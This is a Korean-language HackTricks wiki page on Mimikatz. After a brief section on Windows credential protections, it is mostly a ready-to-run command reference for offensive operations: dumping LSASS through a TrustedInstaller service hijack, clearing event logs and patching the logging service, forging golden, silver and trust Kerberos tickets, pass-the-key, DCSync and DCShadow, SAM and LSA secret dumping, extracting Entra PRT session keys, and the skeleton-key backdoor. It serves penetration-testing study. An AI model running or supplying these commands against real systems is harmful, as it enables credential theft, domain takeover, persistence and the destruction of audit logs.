# Mimikatz

{{#include ../../banners/hacktricks-training.md}}


**이 페이지는 [adsecurity.org](https://adsecurity.org/?page_id=1821)의 페이지를 바탕으로 작성되었습니다.** 자세한 내용은 원문을 확인하세요!<sup>[[3]](#references)</sup>

## <span class="translation-source-anchor" id="lm-and-clear-text-in-memory"></span>메모리에 저장되는 LM 해시와 평문

Windows 8.1 및 Windows Server 2012 R2부터 자격 증명 탈취를 방지하기 위해 중요한 보안 조치가 적용되었습니다.

- 보안을 강화하기 위해 **LM 해시와 평문 비밀번호**는 더 이상 메모리에 저장되지 않습니다. Digest 인증을 비활성화하려면 특정 레지스트리 설정인 _HKEY_LOCAL_MACHINE\SYSTEM\CurrentControlSet\Control\SecurityProviders\WDigest "UseLogonCredential"_ 을 DWORD 값 `0`으로 구성해야 합니다. 이렇게 하면 LSASS에 "평문" 비밀번호가 캐시되지 않습니다.

- **LSA 보호**는 무단 메모리 읽기 및 코드 삽입으로부터 로컬 보안 기관(LSA) 프로세스를 보호하기 위해 도입되었습니다. 이는 LSASS를 보호된 프로세스로 표시하여 구현합니다. LSA 보호를 활성화하는 방법은 다음과 같습니다.
  1. 레지스트리의 _HKEY_LOCAL_MACHINE\SYSTEM\CurrentControlSet\Control\Lsa_ 에서 `RunAsPPL`을 `dword:00000001`로 설정합니다.
  2. 관리 대상 장치 전반에 이 레지스트리 변경을 적용하는 그룹 정책 개체(GPO)를 구현합니다.

이러한 보호 조치에도 불구하고 Mimikatz와 같은 도구는 특정 드라이버를 사용해 LSA 보호를 우회할 수 있지만, 이러한 작업은 이벤트 로그에 기록될 가능성이 높습니다.

최신 워크스테이션에서는 **Windows 11 22H2 이상 및 Windows Server 2025의 도메인 가입 비도메인 컨트롤러 시스템 다수에서 Credential Guard가 기본적으로 활성화**되고, **새로 설치한 Windows 11 22H2 이상에서는 LSASS의 PPL 보호가 기본적으로 활성화**되므로 더욱 중요합니다. 실제로 이는 `sekurlsa::logonpasswords` 명령의 결과가 이전 공격 기법에서 기대하던 것보다 적은 경우가 많고, 공격자는 점점 더 **오프라인 미니덤프**, **Kerberos 키 추출(`sekurlsa::ekeys`)** 또는 **CloudAP/PRT 관련 모듈**로 전환한다는 의미입니다. 보호 방법은 [Windows 자격 증명 보호](credentials-protections.md)를 참조하세요.

### <span class="translation-source-anchor" id="counteracting-sedebugprivilege-removal"></span>SeDebugPrivilege 제거에 대응하기

관리자에게는 일반적으로 프로그램을 디버깅할 수 있도록 SeDebugPrivilege 권한이 부여됩니다. 메모리 덤프를 통해 자격 증명을 추출하는 것은 공격자가 흔히 사용하는 기법이므로, 무단 메모리 덤프를 방지하기 위해 이 권한을 제한할 수 있습니다. 하지만 이 권한을 제거하더라도 TrustedInstaller 계정은 사용자 지정 서비스 구성으로 메모리 덤프를 수행할 수 있습니다.

```bash
sc config TrustedInstaller binPath= "C:\\Users\\Public\\procdump64.exe -accepteula -ma lsass.exe C:\\Users\\Public\\lsass.dmp"
sc start TrustedInstaller
```

이를 통해 `lsass.exe` 메모리를 파일로 덤프할 수 있으며, 파일을 다른 시스템에서 분석해 자격 증명을 추출할 수 있습니다.

```
# privilege::debug
# sekurlsa::minidump lsass.dmp
# sekurlsa::logonpasswords
```

## <span class="translation-source-anchor" id="mimikatz-options"></span>Mimikatz 옵션

Mimikatz를 이용한 이벤트 로그 변조에는 이벤트 로그를 지우고 새 이벤트가 기록되지 않도록 Event 서비스를 패치하는 두 가지 주요 작업이 포함됩니다. 이러한 작업을 수행하는 명령은 다음과 같습니다.

#### <span class="translation-source-anchor" id="clearing-event-logs"></span>이벤트 로그 지우기

Mimikatz는 `event::clear` 명령을 제공합니다. 이 명령은 선택한 클래식 로그에 대해 Windows 이벤트 로그 삭제 API를 호출합니다. 기본값은 `Security`이며, `/log:`를 사용하면 다른 로그를 선택할 수 있습니다. 호출자에게는 해당 로그를 지울 권한이 필요합니다. 이는 새 레코드가 기록되지 않도록 하는 `event::drop`과는 다릅니다.<sup>[[4]](#references)</sup>

```bash
mimikatz "event::clear /log:Security" exit
```

#### <span class="translation-source-anchor" id="experimental-feature-patching-the-event-service"></span>실험적 기능: 이벤트 서비스 패치

- **명령**: `event::drop`
- 이 실험적 명령은 이벤트 로깅 서비스의 동작을 수정하여 새 이벤트가 기록되지 않도록 설계되었습니다.
- 예시: `mimikatz "privilege::debug" "event::drop" exit`

- `privilege::debug` 명령을 사용하면 Mimikatz가 시스템 서비스를 수정하는 데 필요한 권한으로 실행됩니다.
- 그런 다음 `event::drop` 명령이 이벤트 로깅 서비스를 패치합니다.

### <span class="translation-source-anchor" id="kerberos-ticket-attacks"></span>Kerberos 티켓 공격

아래 명령을 빠르게 확인할 수 있는 구문 참고용으로 사용하세요. [골든 티켓](../active-directory-methodology/golden-ticket.md)과 [실버 티켓](../active-directory-methodology/silver-ticket.md) 전용 페이지에는 [다이아몬드 티켓](../active-directory-methodology/diamond-ticket.md) 및 [오버패스 더 해시 / 패스 더 키](../active-directory-methodology/over-pass-the-hash-pass-the-key.md)에 관한 최신 AES/PAC/opsec 관련 세부 정보가 있습니다.

### <span class="translation-source-anchor" id="golden-ticket-creation"></span>골든 티켓 생성

골든 티켓을 사용하면 도메인 전체에서 사용자를 가장해 접근할 수 있습니다. 주요 명령과 매개변수:

- 명령: `kerberos::golden`
- Parameters:
  - `/domain`: 도메인 이름입니다.
  - `/sid`: 도메인의 보안 식별자(SID)입니다.
  - `/user`: 가장할 사용자 이름입니다.
  - `/krbtgt`: 도메인의 KDC 서비스 계정에 대한 NTLM 해시입니다.
  - `/ptt`: 티켓을 메모리에 직접 삽입합니다.
  - `/ticket`: 나중에 사용할 수 있도록 티켓을 저장합니다.

Example:

```bash
mimikatz "kerberos::golden /user:admin /domain:example.com /sid:S-1-5-21-123456789-123456789-123456789 /krbtgt:ntlmhash /ptt" exit
```

### <span class="translation-source-anchor" id="silver-ticket-creation"></span>실버 티켓 생성

실버 티켓은 특정 서비스에 대한 접근 권한을 부여합니다. 주요 명령과 매개변수:

- 명령: 골든 티켓과 비슷하지만 특정 서비스를 대상으로 합니다.
- Parameters:
  - `/service`: 대상으로 삼을 서비스입니다(예: cifs, http).
  - 그 밖의 매개변수는 골든 티켓과 비슷합니다.

Example:

```bash
mimikatz "kerberos::golden /user:user /domain:example.com /sid:S-1-5-21-123456789-123456789-123456789 /target:service.example.com /service:cifs /rc4:ntlmhash /ptt" exit
```

### <span class="translation-source-anchor" id="trust-ticket-creation"></span>트러스트 티켓 생성

Trust Ticket은 신뢰 관계를 활용해 도메인 간 리소스에 액세스하는 데 사용됩니다. 주요 명령 및 매개변수:

- 명령: Golden Ticket과 비슷하지만 신뢰 관계에 사용됩니다.
- Parameters:
  - `/target`: 대상 도메인의 FQDN입니다.
  - `/rc4`: 신뢰 계정의 NTLM 해시입니다.

Example:

```bash
mimikatz "kerberos::golden /domain:child.example.com /sid:S-1-5-21-123456789-123456789-123456789 /sids:S-1-5-21-987654321-987654321-987654321-519 /rc4:ntlmhash /user:admin /service:krbtgt /target:parent.example.com /ptt" exit
```

### <span class="translation-source-anchor" id="additional-kerberos-commands"></span>기타 Kerberos 명령

- **티켓 나열**:

  - 명령: `kerberos::list`
  - 현재 사용자 세션의 모든 Kerberos 티켓을 나열합니다.

- **캐시 전달**: `kerberos::ptc`는 MIT/Heimdal `.ccache` 파일을 읽으며, **아닙니다** `.kirbi` 파일을 읽는 것이 아닙니다. 파일 경로를 위치 인수로 지정합니다: `mimikatz "kerberos::ptc C:\Temp\user.ccache" exit`.<sup>[[5]](#references)</sup>

- **티켓 전달**: `kerberos::ptt`는 `.kirbi` 파일 또는 이러한 파일이 들어 있는 디렉터리를 읽습니다. 위치 경로도 사용하며, `/ticket:`은 사용하지 않습니다: `mimikatz "kerberos::ptt C:\Temp\ticket.kirbi" exit`. 보다 전반적인 작업 흐름은 [티켓 전달](../active-directory-methodology/pass-the-ticket.md)을 참조하세요.<sup>[[6]](#references)</sup>

- **티켓 제거**:
  - 명령: `kerberos::purge`
  - 세션에서 모든 Kerberos 티켓을 지웁니다.
  - 충돌을 방지하기 위해 티켓 조작 명령을 사용하기 전에 유용합니다.

### <span class="translation-source-anchor" id="over-pass-the-hash--pass-the-key"></span>오버 패스 더 해시 / 패스 더 키

`RC4`가 비활성화되었거나 불안정한 경우, Mimikatz는 NT 해시만 사용하는 대신 **AES128/AES256 Kerberos 키**를 현재 로그온 세션에 패치할 수 있습니다. 일반적으로 최신 도메인에서는 `sekurlsa::pth`를 NTLM 전용으로 취급하는 것보다 이 방식이 더 적합합니다.<sup>[[1]](#references)</sup>

```bash
mimikatz "privilege::debug" "sekurlsa::ekeys" exit
mimikatz "sekurlsa::pth /user:svc_sql /domain:corp.local /aes256:<AES256_HEX> /run:powershell.exe" exit
mimikatz "sekurlsa::pth /user:administrator /domain:corp.local /ntlm:<NT_HASH> /impersonate" exit
```

`/impersonate`는 새 콘솔을 생성하는 대신 현재 프로세스를 재사용하므로, 같은 컨텍스트에서 `lsadump::dcsync`와 같은 명령을 바로 실행하려는 경우 유용합니다.

### <span class="translation-source-anchor" id="active-directory-tampering"></span>Active Directory 변조

- **DCShadow**: 컴퓨터가 AD 개체를 조작하는 동안 일시적으로 DC처럼 동작하게 합니다. [DCShadow](../active-directory-methodology/dcshadow.md)를 참조하세요.

  - `mimikatz "lsadump::dcshadow /object:targetObject /attribute:attributeName /value:newValue" exit`

- **DCSync**: DC를 모방하여 암호 데이터를 요청합니다. [DCSync](../active-directory-methodology/dcsync.md)를 참조하세요.
  - `mimikatz "lsadump::dcsync /user:targetUser /domain:targetDomain" exit`

### <span class="translation-source-anchor" id="credential-access"></span>자격 증명 액세스

- **LSADUMP::LSA**: LSA에서 자격 증명을 추출합니다.

  - `mimikatz "lsadump::lsa /inject" exit`

- **LSADUMP::NetSync**: 컴퓨터 계정의 암호 데이터를 사용해 DC를 가장합니다.

  - _원래 컨텍스트에는 NetSync에 대한 특정 명령이 제공되지 않았습니다._

- **LSADUMP::SAM**: 로컬 SAM 데이터베이스에 액세스합니다.

  - `mimikatz "lsadump::sam" exit`

- **LSADUMP::Secrets**: 레지스트리에 저장된 비밀 정보를 복호화합니다.

  - `mimikatz "lsadump::secrets" exit`

- **LSADUMP::SetNTLM**: 사용자의 새 NTLM 해시를 설정합니다.

  - `mimikatz "lsadump::setntlm /user:targetUser /ntlm:newNtlmHash" exit`

- **LSADUMP::Trust**: 트러스트 인증 정보를 가져옵니다.
  - `mimikatz "lsadump::trust" exit`

### <span class="translation-source-anchor" id="cloud-credentials--entra-id"></span>클라우드 자격 증명 / Entra ID

**Entra ID** 또는 **하이브리드 조인** 호스트에서 `sekurlsa::cloudap`는 LSASS의 캐시된 **기본 새로 고침 토큰(PRT)** 자료를 노출할 수 있습니다. 해당 `ProofOfPossesionKey.KeyValue`는 이미 복호화된 키가 아니라 DPAPI로 보호된 세션 키 블롭입니다.<sup>[[7]](#references)[[8]](#references)</sup> `/unprotect`를 사용하려면 `dpapi::cloudapkd`를 `SYSTEM` 권한으로 실행합니다(예: 상승된 Mimikatz 세션에서 `token::elevate` 실행). 또는 먼저 `sekurlsa::dpapi`로 Mimikatz의 키 캐시를 채웁니다. `privilege::debug`만으로는 DPAPI 호출자의 컨텍스트가 바뀌지 않습니다.<sup>[[8]](#references)</sup>

```bash
mimikatz "privilege::debug" "sekurlsa::cloudap" "token::elevate" "dpapi::cloudapkd /keyvalue:<KEYVALUE> /unprotect" exit
mimikatz "dpapi::cloudapkd /context:<CONTEXT> /derivedkey:<DERIVED_KEY> /prt:<PRT>" exit
```

첫 번째 명령에서 가져온 **일치하는** `Context`와 `Derived Key`를 두 번째 명령에 복사합니다. 컨텍스트를 지정하지 않으면 Mimikatz가 새 컨텍스트를 생성합니다. TPM으로 보호된 키라도 Mimikatz는 원래 장치의 TPM을 사용해 서명 키를 파생할 수 있습니다. 평문 키를 내보낼 필요는 없지만, 파생 키 결과가 성공적으로 생성되면 브라우저 쿠키에 서명할 수 있습니다.<sup>[[7]](#references)</sup>

PRT 문자열만으로는 충분하지 않습니다. Microsoft Entra는 연결된 세션 키의 소유 증명을 요구합니다.<sup>[[9]](#references)</sup> 다른 마스터 키 옵션은 [DPAPI 키 복구](../windows-local-privilege-escalation/dpapi-extracting-passwords.md) 를, 클라우드 측 공격 흐름은 [PRT 전달](https://cloud.hacktricks.wiki/en/pentesting-cloud/azure-security/az-lateral-movement-cloud-on-prem/pass-the-prt.html)을 참조하세요.

### <span class="translation-source-anchor" id="miscellaneous"></span>기타

- **MISC::Skeleton**: DC의 LSASS에 백도어를 삽입합니다.
  - `mimikatz "privilege::debug" "misc::skeleton" exit`

### <span class="translation-source-anchor" id="privilege-escalation"></span>권한 상승

- **PRIVILEGE::Backup**: 백업 권한을 획득합니다.

  - `mimikatz "privilege::backup" exit`

- **PRIVILEGE::Debug**: 디버그 권한을 획득합니다.
  - `mimikatz "privilege::debug" exit`

### <span class="translation-source-anchor" id="credential-dumping"></span>자격 증명 덤프

- **SEKURLSA::LogonPasswords**: 로그인한 사용자의 자격 증명을 표시합니다.

  - `mimikatz "sekurlsa::logonpasswords" exit`

- **SEKURLSA::Tickets**: 메모리에서 Kerberos 티켓을 추출합니다.
  - `mimikatz "sekurlsa::tickets /export" exit`

### <span class="translation-source-anchor" id="sid-and-token-manipulation"></span>SID 및 토큰 조작

- **SID::add/modify**: SID 및 SIDHistory를 변경합니다.

  - 추가: `mimikatz "sid::add /user:targetUser /sid:newSid" exit`
  - 수정: _원래 문맥에는 수정을 위한 특정 명령이 없습니다._

- **TOKEN::Elevate**: 토큰을 가장합니다.
  - `mimikatz "token::elevate /domainadmin" exit`

### <span class="translation-source-anchor" id="terminal-services"></span>터미널 서비스

- **TS::MultiRDP**: 여러 RDP 세션을 허용합니다.

  - `mimikatz "ts::multirdp" exit`

- **TS::Sessions**: TS/RDP 세션을 나열합니다.
  - _원래 문맥에는 TS::Sessions에 대한 특정 명령이 제공되지 않았습니다._

### <span class="translation-source-anchor" id="vault"></span>자격 증명 저장소

- Windows 자격 증명 저장소에서 암호를 추출합니다.
  - `mimikatz "vault::cred /patch" exit`




## <span class="translation-source-anchor" id="references"></span>참고 자료

- [1] [해커 도구 – Mimikatz 모듈](https://tools.thehacker.recipes/mimikatz/modules/)
- [2] [Synacktiv – WHFB 및 Entra ID: 새로운 캐시 흐름을 만나 보세요](https://www.synacktiv.com/en/publications/whfb-and-entra-id-say-hello-to-your-new-cache-flow)
- [3] [Mimikatz 명령어 참조](https://adsecurity.org/?page_id=1821)
- [4] [Mimikatz event 모듈 소스](https://github.com/gentilkiwi/mimikatz/blob/master/mimikatz/modules/kuhl_m_event.c)
- [5] [Mimikatz ccache 모듈 소스](https://github.com/gentilkiwi/mimikatz/blob/master/mimikatz/modules/kerberos/kuhl_m_kerberos_ccache.c)
- [6] [Mimikatz Kerberos 모듈 소스](https://github.com/gentilkiwi/mimikatz/blob/master/mimikatz/modules/kerberos/kuhl_m_kerberos.c)
- [7] [Mimikatz CloudAP DPAPI 구현](https://github.com/gentilkiwi/mimikatz/blob/master/mimikatz/modules/dpapi/packages/kuhl_m_dpapi_cloudap.c)
- [8] [Primary Refresh Token 자세히 살펴보기](https://dirkjanm.io/digging-further-into-the-primary-refresh-token/)
- [9] [Microsoft Entra Primary Refresh Token 보호](https://learn.microsoft.com/en-us/entra/identity/devices/concept-primary-refresh-token)
{{#include ../../banners/hacktricks-training.md}}
